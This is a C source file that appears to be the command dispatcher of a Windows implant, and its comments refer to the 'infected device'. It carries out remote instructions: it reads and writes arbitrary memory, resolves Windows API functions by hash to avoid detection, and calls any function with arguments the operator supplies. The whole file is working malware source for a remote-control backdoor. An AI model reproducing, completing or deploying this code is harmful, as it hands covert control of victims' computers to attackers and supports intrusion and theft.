// Author: Diego Garcia Iglesias (dgarcia - TNT) 
#include "../windows_definitions.h"
#include "../constants.h"
#include "code_dispatcher.h"
#include "../FunctionResolver/function_resolver.h"

// The calling convention will vary depending on the architecture of the infected device
// TODO: USE AN IFDEF TO SELECT THE RIGHT STDCALL BASED ON THE CHOSEN ARCHITECTURE
#include "../CallingConventions/x64_windows_stdcall.h"

#define READ_WRITE_DATA_MAX_SIZE (INDEX_T)(IO_TRANSPORT_BUFFER_SIZE - sizeof(PROTODATA) - sizeof(READ_WRITE_OPERATION))

// ATTENTION: BOTH ARGUMENTS ARE INPUT AND OUTPUT
void CodeDispatcher(PPROTODATA pBuffer, SIZE_T* pszBufferSize)
{
	unsigned long i = 0;

	if (pBuffer->Action == READ_OPERATION_CODE)
	{
		// Copy the desired buffer into the response packet
		for (; i < ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Length; i++)
			((PREAD_WRITE_OPERATION)pBuffer->Packet)->Data[i] = ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Address[i];

		// Update the buffer size to transmit the readen data in the response
		*pszBufferSize += ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Length;
	}

	else if (pBuffer->Action == WRITE_OPERATION_CODE)
	{
		// Copy the request packet into the desired address
		for (; i < ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Length; i++)
			((PREAD_WRITE_OPERATION)pBuffer->Packet)->Address[i] = ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Data[i];

		// Update the buffer size to omit the written data in the response
		*pszBufferSize -= ((PREAD_WRITE_OPERATION)pBuffer->Packet)->Length;
	}

	// Else is an execute operation
	else
	{
		if (pBuffer->Action == GETPROCADDR_OPERATION_CODE)
			((PEXECUTE_OPERATION)pBuffer->Packet)->Function = GetProcAddressWithHash(((PEXECUTE_OPERATION)pBuffer->Packet)->Function);
		
		if (!((PEXECUTE_OPERATION)pBuffer->Packet)->Function)
			goto cleanup;

		((PEXECUTE_OPERATION)pBuffer->Packet)->NumberOfArgs = PROXY_EXECUTE( (PEXECUTE_OPERATION)pBuffer->Packet );

		// Adjust the size of the response buffer
		*pszBufferSize = sizeof(PROTODATA) + sizeof(EXECUTE_OPERATION);
	}

cleanup:
	return; // Output is also returned inside the pBuffer BLOB!
}
